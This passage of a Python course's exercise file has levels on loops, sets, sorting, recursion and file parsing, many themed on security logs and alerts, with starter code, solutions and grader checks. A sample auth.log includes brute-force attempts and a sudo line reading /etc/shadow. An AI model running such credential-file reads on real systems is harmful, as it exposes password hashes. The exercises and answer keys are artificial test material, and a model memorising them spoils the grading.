Real log parsing is mostly this: find a fixed marker, then cut the variable parts out around it. The "invalid user" variant is worth remembering: an attacker guessing names produces it, while someone guessing the password of a real account does not.

## check

- case main: Parses every kind of line

@@@ level py-71
title: Lock the door
act: 2
concepts: while loops
read: python-loops

## learn

A `for` loop goes through a list. A `while` loop keeps going **for as long as a test is true**. Use it when you do not know how many times you will need.

```python run
water = 10
while water > 0:
    print(water, "litres left")
    water = water - 4
print("empty")
```

Something inside the loop has to change, or the test stays true and the loop never ends. Here, `water` gets smaller each time.

## brief

An account locks after too many wrong passwords, and each lock is **twice as long** as the one before. The first lasts 1 minute.

Read a number of minutes, and print each lock until one is **at least** that long. For `10`:

```text
1
2
4
8
16
```

## files

```stdin case=main
10
```

```stdin case=exact
8
```

```stdin case=one
1
```

## starter

```python starter
limit = int(input())
lock = 1

# While lock is less than the limit: print it, then double it.

print(lock)
```

## solution

```python solution
limit = int(input())
lock = 1

while lock < limit:
    print(lock)
    lock = lock * 2

print(lock)
```

## hints

- The line is `while lock < limit:`.
- Inside, print `lock` first and double it second.
- The last `print()` is already there. It shows the first lock that is long enough.

## debrief

Waiting longer after each failure is called **backoff**. It hardly bothers a person who mistyped, and it ruins the day of a script trying millions of passwords.

## check

- case main: At least 10 minutes
- case exact: Exactly 8 minutes
- case one: The first lock is enough
- require /\bwhile\b/: Use a while loop.

@@@ level py-25
title: Heartbeat
act: 2
concepts: for, range(), the % operator, elif
read: python-basics

## learn

`%` gives you the **remainder** of a division. When the remainder is 0, the number divides exactly.

```python run
for n in range(1, 7):
    if n % 2 == 0:
        print(n, "is even")
```

`range(1, 7)` counts from 1 up to 6. It stops **before** the last number, so to include `n`, write `range(1, n + 1)`.

When a number could pass more than one test, put the strictest test first.

## brief

A monitor ticks once a second. Write `heartbeat(n)`, which **returns a list** with one word per tick from 1 to `n`:

- `"scan"` when the tick divides by 3
- `"report"` when it divides by 5
- `"scan+report"` when it divides by both
- the tick itself, as text, otherwise

## starter

```python starter
def heartbeat(n):
    ticks = []
    for tick in range(1, n):
        ticks.append(str(tick))
    return ticks
```

## solution

```python solution
def heartbeat(n):
    ticks = []
    for tick in range(1, n + 1):
        if tick % 15 == 0:
            ticks.append("scan+report")
        elif tick % 3 == 0:
            ticks.append("scan")
        elif tick % 5 == 0:
            ticks.append("report")
        else:
            ticks.append(str(tick))
    return ticks
```

```python tail
print(" ".join(heartbeat(15)))
print(heartbeat(1), heartbeat(0))
print(heartbeat(30)[-1], len(heartbeat(30)))
```

## hints

- `tick % 3 == 0` is true when `tick` divides by 3 with nothing left over.
- `range(1, n)` stops **before** `n`. You need one more.
- Test the "both" case first. An `elif` chain stops at the first match.

## debrief

This is FizzBuzz, the best known interview warm-up. It checks three things: loop bounds, the remainder operator and the order of your conditions.

## check

- case main: 1, 15 and 30 ticks

@@@ level py-72
title: Straight columns
act: 2
concepts: f-string widths, tuples
read: python-strings

## learn

A colon inside the curly brackets says how wide to make a value. `<` puts it on the left and `>` puts it on the right.

```python run
for name, price in [("tea", 2), ("coffee", 13)]:
    print(f"{name:<8}{price:>4}")
```

`{name:<8}` fills the name out to 8 characters with spaces. `{price:>4}` puts the number at the right of 4.

The loop also shows **unpacking**: each item is a pair, and `name, price` gives each half its own name.

## brief

Print the list as a table. The host goes on the left in **10** characters, and the count goes on the right in **6**:

```text
web01         12
db02           3
mail01       140
```

## starter

```python starter
rows = [("web01", 12), ("db02", 3), ("mail01", 140)]

for host, count in rows:
    print(f"{host} {count}")
```

## solution

```python solution
rows = [("web01", 12), ("db02", 3), ("mail01", 140)]

for host, count in rows:
    print(f"{host:<10}{count:>6}")
```

## hints

- Take out the space between the two sets of curly brackets. The widths make the gap.
- The host is `{host:<10}`.
- The count is `{count:>6}`.

## debrief

Numbers on the right line up by their units, so a big one stands out before you have read any of them.

## check

- case main: Three hosts

@@@ level py-26
title: Mirror match
act: 2
concepts: string methods, slicing, bool
read: python-strings

## learn

A **slice** takes part of some text or a list: `[start:stop:step]`. A step of `-1` goes backwards, which reverses it.

```python run
word = "Stop 9!"
print(word[::-1])
print([c for c in word if c.isalpha()])
```

The second line builds a list with a loop inside the brackets: every `c` in the word, but only if it is a letter. `.isalnum()` says yes to letters **and** digits.

## brief

Write `is_mirror(text)`. It returns `True` when the text reads the same in both directions, looking only at letters and digits and ignoring case.

`"Was it a rat I saw?"` is a mirror. `"beacon"` is not. Text with no letters or digits counts as a mirror.

## starter

```python starter
def is_mirror(text):
    return text == text[::-1]
```

## solution

```python solution
def is_mirror(text):
    clean = [c for c in text.lower() if c.isalnum()]
    return clean == clean[::-1]
```

```python tail
for text in ["level", "beacon", "Was it a rat I saw?", "10.0.0.01", "10.0.0.1", "", "?!", "Ab"]:
    print(repr(text), is_mirror(text))
```

## hints

- `text[::-1]` is the text reversed.
- `c.isalnum()` is true for letters and digits.
- Clean the text first, then compare it with its reverse.

## debrief

Normalise first, then compare. The same habit matters in security checks: a filter that compares raw text is easy to dodge with a capital letter or an extra dot.

## check

- case main: Eight strings, two of them awkward

@@@ level py-73
title: Side by side
act: 2
concepts: zip(), enumerate()
read: python-loops

## learn

`zip()` walks through two lists together, and gives you one item from each. `enumerate()` numbers the items as you go.

```python run
names = ["Ann", "Bob"]
scores = [7, 9]

for name, score in zip(names, scores):
    print(name, "scored", score)

for number, name in enumerate(names, 1):
    print(number, name)
```

The `1` tells `enumerate()` where to start counting. Without it, it starts at 0.

## brief

Two lists hold the same checks before and after an update, in the same order. Print the **number** of each check whose result changed, counting from 1, and what happened to it:

```text
2: ok -> fail
4: fail -> ok
```

## starter

```python starter
before = ["ok", "ok", "fail", "fail"]
after = ["ok", "fail", "fail", "ok"]

for old, new in zip(before, after):
    print(old, new)
```

## solution

```python solution
before = ["ok", "ok", "fail", "fail"]
after = ["ok", "fail", "fail", "ok"]

for number, (old, new) in enumerate(zip(before, after), 1):
    if old != new:
        print(f"{number}: {old} -> {new}")
```

## hints

- Only print when `old != new`.
- For the number, wrap the `zip` in `enumerate(..., 1)`.
- `enumerate` gives a number and a pair, so the loop starts `for number, (old, new) in`.
- A counter that you add to yourself works just as well.

## debrief

`zip()` stops at the end of the shorter list and says nothing about it. If the lists should be the same length, check that first.

## check

- case main: Four checks

@@@ level py-27
title: What changed?
act: 2
concepts: sets, union, difference, sorted()
read: python-collections

## learn

A **set** holds each value once, in no particular order. Two sets can be compared in one step.

```python run
mine = {"tea", "milk", "jam"}
yours = {"milk", "rice"}

print(sorted(mine - yours))
print(sorted(mine & yours))
print(", ".join(sorted(yours - mine)) or "nothing")
```

`-` keeps what is only in the first, and `&` keeps what is in both. `or` gives you the second value when the first one is empty.

## brief

Two network scans, one host per line: `monday.txt` and `friday.txt`. A host can appear more than once.

Print what changed, with each list sorted alphabetically and joined by commas:

```text
new: cam07
gone: hr-old
same: 2
```

Print `none` when a list is empty.

## files

```file monday.txt
web01
db01
hr-old
web01
```

```file friday.txt
db01
web01
cam07
```

```file monday.txt case=same
db01
web01
```

```file friday.txt case=same
web01
db01
db01
```

```file monday.txt case=many
a1
b2
c3
```

```file friday.txt case=many
z9
c3
k4
d5
```

## starter

```python starter
with open("monday.txt") as f:
    monday = f.read().split()
with open("friday.txt") as f:
    friday = f.read().split()

print("same:", len(monday))
```

## solution

```python solution
def read_hosts(path):
    with open(path) as f:
        return set(f.read().split())


monday = read_hosts("monday.txt")
friday = read_hosts("friday.txt")

print("new:", ", ".join(sorted(friday - monday)) or "none")
print("gone:", ", ".join(sorted(monday - friday)) or "none")
print("same:", len(monday & friday))
```

## hints

- `set(items)` drops duplicates.
- `friday - monday` is everything in Friday's set that is not in Monday's.
- `a & b` is what both sets share.
- `", ".join(sorted(x)) or "none"` handles the empty case: an empty string is false.

## debrief

Set operations turn "what changed?" into one line. They are also fast: looking up one item in a set takes the same time however large the set is, while a list has to be searched from the start.

## check

- case main: Monday to Friday
- case same: Nothing changed
- case many: Several new hosts

@@@ level py-74
title: The noisiest one
act: 2
concepts: max(), sum(), key=
read: python-collections

## learn

`sum()`, `min()` and `max()` work on a whole list. For a dictionary, `max()` looks at the **keys**. Add `key=` to say what to compare.

```python run
ages = {"Rex": 4, "Tom": 11, "Kit": 2}

print(max(ages))
print(max(ages, key=ages.get))
print(sum(ages.values()))
```

The first line gives `Tom`, but only because T comes last in the alphabet. The second asks for the key with the biggest value, which is what we wanted.

## brief

`alerts` holds how many alerts each host raised. Print the noisiest host, and its share of all the alerts with no decimal places:

```text
web01 raised 60% of 50 alerts
```

## starter

```python starter
alerts = {"db02": 12, "web01": 30, "mail01": 8}

total = 0
noisiest = max(alerts)
print(f"{noisiest} raised {alerts[noisiest]}% of {total} alerts")
```

## solution

```python solution
alerts = {"db02": 12, "web01": 30, "mail01": 8}

total = sum(alerts.values())
noisiest = max(alerts, key=alerts.get)
share = alerts[noisiest] / total * 100
print(f"{noisiest} raised {share:.0f}% of {total} alerts")
```

## hints

- The starter code picks the right host by luck. Make it compare the counts: `max(alerts, key=alerts.get)`.
- The total is `sum(alerts.values())`.
- The share is the host's count divided by the total, times 100. `:.0f` shows no decimals.

## debrief

A single noisy host is often a broken rule and not an attack. Fixing that one rule can cut a team's workload in half.

## check

- case main: Three hosts
- require /key\s*=|sorted|for /: Compare the counts, not the names.

@@@ level py-28
title: Triage order
act: 2
concepts: sorted(), key=, lambda, tuples
read: python-collections, python-functions

## learn

`sorted()` can sort by anything you can work out from an item. Give it a small function as `key`.

```python run
SIZE = {"small": 0, "medium": 1, "large": 2}
cups = [("tea", "large"), ("milk", "small"), ("cocoa", "large")]

print(sorted(cups, key=lambda cup: (SIZE[cup[1]], cup[0])))
print(sorted([3, 9, 5], key=lambda n: -n))
```

The key can be a **tuple**: sort by the first part, then use the second to settle ties. A minus sign turns a number's order round.

## brief

Write `triage(alerts)`. Each alert is a dict with `host`, `severity` and `age` (minutes). Return a **new** list sorted by:

1. severity: `critical`, `high`, `medium`, then `low`
2. age, oldest first
3. host, alphabetically

Leave the original list as it was.

## starter

```python starter
def triage(alerts):
    alerts.sort(key=lambda a: a["severity"])
    return alerts
```

## solution

```python solution
RANK = {"critical": 0, "high": 1, "medium": 2, "low": 3}


def triage(alerts):
    return sorted(alerts, key=lambda a: (RANK[a["severity"]], -a["age"], a["host"]))
```

```python tail
_alerts = [
    {"host": "web02", "severity": "low", "age": 400},
    {"host": "db01", "severity": "high", "age": 12},
    {"host": "web01", "severity": "critical", "age": 3},
    {"host": "app01", "severity": "high", "age": 45},
    {"host": "aaa01", "severity": "high", "age": 12},
    {"host": "vpn01", "severity": "medium", "age": 9},
    {"host": "hr01", "severity": "critical", "age": 30},
]
_before = [a["host"] for a in _alerts]
for a in triage(_alerts):
    print(f"{a['severity']:<9}{a['age']:>4}  {a['host']}")
print("original untouched:", _before == [a["host"] for a in _alerts])
print(triage([]))
```

## hints

- Alphabetical order puts `critical` before `high` but `low` before `medium`. Map each word to a number.
- A key can be a tuple. Python compares the first items, then the second, and so on.
- `-a["age"]` turns ascending order into descending.
- `sorted()` returns a new list. `.sort()` changes the list you were given.

## debrief

Sorting by a tuple key is the standard way to break ties. Changing a list that belongs to the caller is a side effect: it works today and surprises someone later.

## check

- case main: Seven alerts and an empty list

@@@ level py-75
title: Pack them together
act: 2
concepts: dictionaries of lists, setdefault()
read: python-dictionaries

## learn

A dictionary's value can be a list. That is how you **group** things: one key, many items.

`setdefault(key, [])` gives you the list for a key, and makes an empty one first if there is none.

```python run
pets = [("cat", "Tom"), ("dog", "Rex"), ("cat", "Kit")]
groups = {}

for kind, name in pets:
    groups.setdefault(kind, []).append(name)

print(groups)
```

## brief

`logins.txt` has a user and a host on each line. Group the hosts by user, then print one line for each user in alphabetical order. The hosts stay in the order they appear:

```text
ana: web01, db02
ben: mail01
```

## files

```file logins.txt
ben mail01
ana web01
ana db02
```

```file logins.txt case=more
zoe web01
ana web01
zoe db02
zoe mail01
```

## starter

```python starter
hosts_by_user = {}

with open("logins.txt") as f:
    for line in f:
        user, host = line.split()
        # Add the host to this user's list.

for user in sorted(hosts_by_user):
    print(f"{user}: {', '.join(hosts_by_user[user])}")
```

## solution

```python solution
hosts_by_user = {}

with open("logins.txt") as f:
    for line in f:
        user, host = line.split()
        hosts_by_user.setdefault(user, []).append(host)

for user in sorted(hosts_by_user):
    print(f"{user}: {', '.join(hosts_by_user[user])}")
```

## hints

- One line is enough: `hosts_by_user.setdefault(user, []).append(host)`.
- The long way: if the user is not in the dictionary, give them an empty list. Then append.

## debrief

Group first, then look at each group. Who logged in to the most machines? Which address used the most names? They all start here.

## check

- case main: Two users
- case more: Another day

@@@ level py-29
title: Only the useful parts
act: 2
concepts: list and dict comprehensions, nested data
read: python-collections

## learn

A **comprehension** builds a new list in one line. Read it as "this, for each of these, if this is true".

```python run
pets = [{"name": "Tom", "toys": ["ball", "mouse"]}, {"name": "Rex", "toys": []}]

print([p["name"] for p in pets if p["toys"]])
print([toy for p in pets for toy in p["toys"]])
print({p["name"]: len(p["toys"]) for p in pets})
```

The second one has two loops, read from left to right. Curly brackets build a set, or a dictionary when there is a colon.

## brief

`hosts` is already defined for you: a list of dicts, each with a `name` and a list of `ports`. Using **comprehensions**, build:

- `exposed`: names of hosts with port 23 or 3389 open, in the original order
- `every_port`: every open port across all hosts, once each, sorted
- `by_name`: a dict of host name to number of open ports, leaving out hosts with none

The checker prints all three.

## starter

```python starter
hosts = [
    {"name": "web01", "ports": [80, 443]},
    {"name": "old01", "ports": [23, 80]},
    {"name": "lab01", "ports": []},
    {"name": "win01", "ports": [445, 3389, 5985]},
]
RISKY = {23, 3389}

exposed = []
every_port = []
by_name = {}
```

## solution

```python solution
hosts = [
    {"name": "web01", "ports": [80, 443]},
    {"name": "old01", "ports": [23, 80]},
    {"name": "lab01", "ports": []},
    {"name": "win01", "ports": [445, 3389, 5985]},
]
RISKY = {23, 3389}

exposed = [h["name"] for h in hosts if any(p in RISKY for p in h["ports"])]
every_port = sorted({p for h in hosts for p in h["ports"]})
by_name = {h["name"]: len(h["ports"]) for h in hosts if h["ports"]}
```

```python tail
print(exposed)
print(every_port)
print(by_name)
```

## hints

- The shape is `[what for item in items if test]`.
- `any(p in RISKY for p in h["ports"])` is true if at least one port is risky.
- Two `for` parts read left to right, like nested loops: `for h in hosts for p in h["ports"]`.
- Curly brackets with `key: value` make a dict. Without the colon they make a set.

## debrief

A comprehension says what you want rather than how to loop. If it needs more than two `for` or `if` parts, write a normal loop: the next reader will thank you.

## check

- case main: All three collections
- require /for .+ in .+[\]})]/: Use comprehensions rather than filling the lists in by hand.

@@@ level py-76
title: Sensible defaults
act: 2
concepts: default arguments, keyword arguments
read: python-functions

## learn

A parameter can have a **default**: the value it gets when nobody gives one. You can also give arguments by name, in any order.

```python run
def order(drink, size="small", sugar=False):
    text = f"{size} {drink}"
    if sugar:
        text += " with sugar"
    return text

print(order("tea"))
print(order("tea", "large"))
print(order("coffee", sugar=True))
```

Parameters with a default go after those without one.

## brief

Write `alert(host, level="info", count=1)`. It returns text such as:

- `alert("web01")` gives `[INFO] web01`
- `alert("web01", "high")` gives `[HIGH] web01`
- `alert("db02", count=3)` gives `[INFO] db02 (x3)`

The level is always shown in capitals. The count is only shown when it is more than 1.

## starter

```python starter
def alert(host):
    return f"[INFO] {host}"
```

## solution

```python solution
def alert(host, level="info", count=1):
    text = f"[{level.upper()}] {host}"
    if count > 1:
        text += f" (x{count})"
    return text
```

```python tail
print(alert("web01"))
print(alert("web01", "high"))
print(alert("db02", count=3))
print(alert("db02", count=2, level="low"))
print(alert("db02", "low", 1))
```

## hints

- The first line is `def alert(host, level="info", count=1):`.
- `level.upper()` makes the capitals.
- Build the text first, and add ` (x3)` to the end only if `count > 1`.

## debrief

Good defaults make the common case short. Never use a list or a dictionary as a default, though: Python makes it once and shares it between every call.

## check

- case main: Five different calls

@@@ level py-30
title: Bad input
act: 2
concepts: try, except, raise, ValueError
read: python-errors

## learn

When something goes wrong, Python **raises** an error. `try` and `except` let you deal with it instead of stopping.

```python run
def read_age(text):
    age = int(text)
    if age < 0:
        raise ValueError(f"too young: {text!r}")
    return age

for text in ["31", "-4", "old"]:
    try:
        print(read_age(text))
    except ValueError as error:
        print("problem:", error)
```

`raise` makes an error of your own. The loop carries on, because each problem is caught inside it. `!r` shows the text with its quotes.

## brief

Write `parse_port(text)`:

- return the port as a whole number when `text` holds one from 1 to 65535 (spaces around it are fine)
- otherwise **raise** `ValueError` with the message `bad port: <text>`, showing the text with `!r`

Then write `parse_all(items)`. It returns two lists: the good ports, and the error messages. One bad item must not stop the rest.

## starter

```python starter
def parse_port(text):
    return int(text)


def parse_all(items):
    ports = []
    errors = []
    for item in items:
        ports.append(parse_port(item))
    return ports, errors
```

## solution

```python solution
def parse_port(text):
    try:
        port = int(text)
    except ValueError:
        raise ValueError(f"bad port: {text!r}") from None
    if not 1 <= port <= 65535:
        raise ValueError(f"bad port: {text!r}")
    return port


def parse_all(items):
    ports = []
    errors = []
    for item in items:
        try:
            ports.append(parse_port(item))
        except ValueError as error:
            errors.append(str(error))
    return ports, errors
```

```python tail
print(parse_port(" 443 "))
for _bad in ["0", "65536", "ssh", ""]:
    try:
        print("no error for", repr(_bad), parse_port(_bad))
    except ValueError as _error:
        print(_error)
_ports, _errors = parse_all(["22", "http", "8080", "-1", "65535"])
print(_ports)
print(_errors)
```

## hints

- `int("ssh")` already raises `ValueError`, but with a different message. Catch it and raise your own.
- `f"{text!r}"` shows the text in quotes, so an empty string is visible.
- Check the range after converting.
- In `parse_all`, put the `try` **inside** the loop.

## debrief

Raise an error where the problem is found. Catch it where you know what to do about it. A bare `except:` also hides typos and Ctrl+C, so always name the error you expect.

## check

- case main: Good, bad and borderline ports
- forbid /except\s*:/: Name the exception you catch: a bare except hides real bugs.

@@@ level py-31
title: Balanced
act: 2
concepts: stacks, append(), pop(), dicts
read: python-structures

## learn

A **stack** is a list where you only touch the end. The last thing you put on is the first you take off, like a pile of plates.

```python run
plates = []
plates.append("blue")
plates.append("red")
print(plates[-1])
print(plates.pop())
print(plates)
```

`append()` puts one on top, `[-1]` looks at the top and `pop()` takes it off. Brackets work the same way: the last one opened must be the first one closed.

## brief

A detection rule is broken if its brackets do not match. Write `first_problem(rule)`:

- return `None` when every `(`, `[` and `{` is closed by the right partner, in the right order
- otherwise return the **position** (from 0) of the first bracket that breaks the rule
- if the text ends with brackets still open, return the position of the **last** one opened

Ignore all other characters.

## starter

```python starter
PAIRS = {")": "(", "]": "[", "}": "{"}


def first_problem(rule):
    stack = []
    for position, char in enumerate(rule):
        pass
    return None
```

## solution

```python solution
PAIRS = {")": "(", "]": "[", "}": "{"}


def first_problem(rule):
    stack = []
    for position, char in enumerate(rule):
        if char in PAIRS.values():
            stack.append((char, position))
        elif char in PAIRS:
            if not stack or stack[-1][0] != PAIRS[char]:
                return position
            stack.pop()
    return stack[-1][1] if stack else None
```

```python tail
for rule in ["(port == 22)", "a[1] and (b or {c})", "(a or b", "a)", "(a]", "([)]", "((x)", "", "no brackets"]:
    print(repr(rule), first_problem(rule))
```

## hints

- A list works as a stack: `append()` pushes, `pop()` takes the newest item off.
- Push every opening bracket along with its position.
- A closing bracket must match the item on top. If the stack is empty, that is a problem too.
- After the loop, anything left on the stack was never closed.

## debrief

Last in, first out. Stacks sit behind undo buttons, function calls and every parser. Any time you meet nested pairs, reach for one.

## check

- case main: Nine rules, some broken

@@@ level py-32
title: Folders in folders
act: 2
concepts: recursion, base case, isinstance()
read: python-recursion

## learn

A **recursive** function calls itself on a smaller part of the problem. It needs a case where it stops.

```python run
def count_items(box):
    total = 0
    for thing in box:
        if isinstance(thing, list):
            total += count_items(thing)
        else:
            total += 1
    return total

print(count_items(["pen", ["cup", ["key"]], "map"]))
```

`isinstance(thing, list)` asks whether `thing` is a list. If so, it is a box inside the box, and the same function counts what is in it.

## brief

`tree` is a nested dict. A value is either a file size in bytes (a number) or another folder (a dict). Write two functions:

- `total_size(tree)`: the bytes in this folder and everything below it
- `find_paths(tree, ending)`: a sorted list of full paths, joined with `/`, whose names end with `ending`

Folders can be any depth, so the functions should call themselves.

## starter

```python starter
def total_size(tree):
    total = 0
    for name, item in tree.items():
        total += item
    return total


def find_paths(tree, ending, prefix=""):
    return []
```

## solution

```python solution
def total_size(tree):
    total = 0
    for item in tree.values():
        total += total_size(item) if isinstance(item, dict) else item
    return total


def find_paths(tree, ending, prefix=""):
    found = []
    for name, item in tree.items():
        path = prefix + name
        if isinstance(item, dict):
            found.extend(find_paths(item, ending, path + "/"))
        elif name.endswith(ending):
            found.append(path)
    return sorted(found)
```

```python tail
_tree = {
    "readme.txt": 120,
    "www": {
        "index.php": 900,
        "uploads": {"cat.jpg": 48000, "cat.jpg.php": 310, "old": {"x.php": 15}},
        "empty": {},
    },
    "etc": {"app.conf": 75},
}
print(total_size(_tree), total_size({}))
print(find_paths(_tree, ".php"))
print(find_paths(_tree, ".conf"), find_paths(_tree, ".exe"))
```

## hints

- The base case is a number: there is nothing further down. The recursive case is a dict.
- `isinstance(item, dict)` tells you which one you have.
- Pass the path so far down in `prefix`, and add `/` when you step into a folder.
- `list.extend()` adds every item from another list.

## debrief

A recursive function needs two things: a case that stops, and a call on something smaller. File systems, JSON and process trees all have this shape.

## check

- case main: A tree four levels deep

@@@ level py-33
title: Halve it
act: 2
concepts: binary search, while, //
read: python-structures

## learn

To find a name in a phone book, you open it in the middle and throw half away. Then you do it again. That is a **binary search**.

Keep two markers, `low` and `high`, around the part you still have to search. Look at the middle:

```python run
low, high = 0, 100
middle = (low + high) // 2
print(middle)
low = middle + 1
print(low, high, (low + high) // 2)
```

`//` divides and drops the remainder, because an index must be a whole number. If the middle is too small, everything before it is too. Each look halves what is left, so 20 looks are enough for a million items.

## brief

`times` is a sorted list of numbers with millions of entries, so reading all of it is too slow. Write `first_at_or_after(times, start)`:

- return the **index** of the first value that is `>= start`
- return `len(times)` if there is none

Use a binary search: look at the middle, throw away half, repeat. The checker counts how many items you look at and allows 25.

## starter

```python starter
def first_at_or_after(times, start):
    for index in range(len(times)):
        if times[index] >= start:
            return index
    return len(times)
```

## solution

```python solution
def first_at_or_after(times, start):
    low, high = 0, len(times)
    while low < high:
        middle = (low + high) // 2
        if times[middle] < start:
            low = middle + 1
        else:
            high = middle
    return low
```

```python tail
class _Counted:
    """Behaves like a sorted list of even numbers and counts each look."""

    def __init__(self, size):
        self.size = size
        self.looks = 0

    def __len__(self):
        return self.size

    def __getitem__(self, index):
        self.looks += 1
        if self.looks > 60:
            raise RuntimeError("too many looks: use a binary search")
        if not 0 <= index < self.size:
            raise IndexError("list index out of range")
        return index * 2


for _start in [0, 7, 8, 1_999_998, 1_999_999, 5_000_000]:
    _times = _Counted(1_000_000)
    print(_start, first_at_or_after(_times, _start), "within 25 looks:", _times.looks <= 25)
print(first_at_or_after([], 5), first_at_or_after([3, 3, 3], 3), first_at_or_after([1, 4, 4, 9], 4))
```

## hints

- Keep two markers, `low` and `high`. The answer is always between them.
- If the middle value is too small, the answer is after it: `low = middle + 1`.
- Otherwise the middle could be the answer, so keep it: `high = middle`.
- When the markers meet, that is the answer.

## debrief

A million entries take about 20 looks instead of a million. Python ships this as `bisect.bisect_left`, which is what you should use at work. Knowing how it works is what lets you spot where it fits.

## check

- case main: A million entries, 25 looks

@@@ level py-34
title: Three bugs
act: 2
concepts: debugging, default arguments, edge cases
read: python-errors, python-functions

## learn

Nothing is wrong with this code's spelling, so Python gives no error. To find this kind of bug, **test the edges**: an empty list, one item, calling it twice.

```python run
def add_guest(name, guests=[]):
    guests.append(name)
    return guests

print(add_guest("ana"))
print(add_guest("ben"))
```

The second list should only have `ben` in it. Python makes a default value **once**, when it reads the `def` line, and every call shares it.

## brief

A colleague wrote this module and went on leave. The code runs, but it is wrong. Fix it so that it does what the docstrings say:

- `average` of an empty list should be `0`
- `add_tag` must not share tags between calls
- `chunks` must not lose the end of the list

Change as little as you can.

## starter

```python starter
def average(numbers):
    """Mean of the numbers, or 0 for an empty list."""
    return sum(numbers) / len(numbers)


def add_tag(tag, tags=[]):
    """Return a list of tags with one more added. A new list by default."""
    tags.append(tag)
    return tags


def chunks(items, size):
    """Split items into lists of at most size items."""
    return [items[i:i + size] for i in range(0, len(items) - size, size)]
```

## solution

```python solution
def average(numbers):
    """Mean of the numbers, or 0 for an empty list."""
    if not numbers:
        return 0
    return sum(numbers) / len(numbers)


def add_tag(tag, tags=None):
    """Return a list of tags with one more added. A new list by default."""
    return [*(tags or []), tag]


def chunks(items, size):
    """Split items into lists of at most size items."""
    return [items[i:i + size] for i in range(0, len(items), size)]
```

```python tail
print(average([2, 4, 9]), average([]))
print(add_tag("phishing"), add_tag("c2"), add_tag("c2", ["old"]))
print(chunks([1, 2, 3, 4, 5], 2), chunks([1, 2, 3, 4], 2), chunks([], 3), chunks([1], 5))
```

## hints

- What is `sum([]) / len([])`? Handle the empty list first.
- A default value is created **once**, when the function is defined. Every call shares that one list.
- The usual fix is `tags=None`, then build a new list inside.
- Work through `range(0, len(items) - size, size)` by hand with five items and a size of 2.

## debrief

Empty input, shared mutable defaults and off-by-one ranges: three of the most common Python bugs. When code misbehaves, find the smallest input that shows the problem before you change anything.

## check

- case main: Each function, with edge cases

@@@ level py-07
title: Count the failures
act: 3
concepts: open(), with, reading files line by line
read: python-files

## brief

Now the real log. The file `auth.log` sits next to your script (open the **auth.log** tab to read it). Count the lines that record a failed password and print:

```text
7 failed logins
```

The hidden check runs your script against a different day's log.

## files

```file auth.log
Mar 14 02:10:41 web01 sshd[2190]: Accepted publickey for deploy from 10.0.4.12 port 50110 ssh2
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:13:20 web01 sshd[2207]: Connection closed by 203.0.113.9 port 52170 [preauth]
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:14:05 web01 sshd[2212]: Failed password for invalid user admin from 198.51.100.23 port 40031 ssh2
Mar 14 02:15:00 web01 CRON[2230]: pam_unix(cron:session): session opened for user root
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
Mar 14 02:16:51 web01 sshd[2242]: Failed password for deploy from 192.0.2.44 port 1023 ssh2
Mar 14 02:17:30 web01 sshd[2250]: Accepted password for deploy from 192.0.2.44 port 1030 ssh2
Mar 14 02:20:00 web01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/cat /etc/shadow
```

```file auth.log case=quiet
Mar 15 08:00:01 web01 sshd[3001]: Accepted publickey for deploy from 10.0.4.12 port 51000 ssh2
Mar 15 08:05:00 web01 CRON[3010]: pam_unix(cron:session): session opened for user root
```

```file auth.log case=busy
Mar 16 03:00:01 web01 sshd[4001]: Failed password for root from 203.0.113.80 port 40001 ssh2
Mar 16 03:00:02 web01 sshd[4002]: Failed password for root from 203.0.113.80 port 40002 ssh2
Mar 16 03:00:03 web01 sshd[4003]: Failed password for root from 203.0.113.80 port 40003 ssh2
Mar 16 03:00:04 web01 sshd[4004]: Failed password for root from 203.0.113.80 port 40004 ssh2
Mar 16 03:01:00 web01 sshd[4010]: Failed none for root from 203.0.113.80 port 40010 ssh2
```

## starter

```python starter
count = 0
with open("auth.log") as log:
    for line in log:
        # Add one to count when this line records a failed password.
        pass

print(f"{count} failed logins")
```

## solution

```python solution
count = 0
with open("auth.log") as log:
    for line in log:
        if "Failed password" in line:
            count += 1

print(f"{count} failed logins")
```

## hints

- `"Failed password" in line` is `True` when the text appears anywhere in the line.
- `count += 1` adds one.
- Be precise: a `Failed none` line is a different event (no password was tried), so match the whole phrase `Failed password`.

## debrief

`with open(...) as log:` closes the file for you, even if something goes wrong, and looping over the file object reads it one line at a time, so the same script copes with a log of a few kilobytes or a few gigabytes.

## check

- case main: The sample log
- case quiet: A quiet morning
- case busy: A noisy night

@@@ level py-77
title: First and last seen
act: 3
concepts: files, dictionaries, tracking state
read: python-files, python-dictionaries

## brief

`door.log` has a time, a name and a direction on each line, in time order. For each person, print when they were **first** and **last** seen, in alphabetical order:

```text
ana 08:01 17:30
ben 08:05 08:05
```

## files

```file door.log
08:01 ana in
08:05 ben in
12:00 ana out
12:45 ana in
17:30 ana out
```

```file door.log case=busy
07:10 zoe in
07:11 cat in
07:12 zoe out
07:13 dan in
09:00 cat out
```

## starter

```python starter
first = {}
last = {}

with open("door.log") as f:
    for line in f:
        time, name, direction = line.split()
        # Remember the first and the last time for this name.

for name in sorted(first):
    print(name, first[name], last[name])
```

## solution

```python solution
first = {}
last = {}

with open("door.log") as f:
    for line in f:
        time, name, direction = line.split()
        if name not in first:
            first[name] = time
        last[name] = time

for name in sorted(first):
    print(name, first[name], last[name])
```

## hints

- Only store the first time if the name is not in `first` yet.
- Store the last time on every line. Each one replaces the one before, so the final one stays.

## debrief

First seen and last seen are the first two things an investigator asks about any address, file or account. They tell you where to start reading, and where you can stop.

## check

- case main: Two people
- case busy: Another morning

@@@ level py-78
title: Status report
act: 3
concepts: grouping, integer division, sorting
read: python-files, python-dictionaries

## brief

Web servers answer each request with a status code. The first digit gives its family: `2` worked, `3` moved, `4` was the visitor's mistake and `5` was the server's.

Each line of `access.log` is `address path status`. Count each family and print them in order:

```text
2xx: 3
4xx: 2
5xx: 1
```

Leave out any family that never appears.

## files

```file access.log
10.0.0.5 / 200
10.0.0.5 /about 200
10.0.0.9 /admin 403
10.0.0.9 /old 404
10.0.0.5 /buy 500
10.0.0.7 / 204
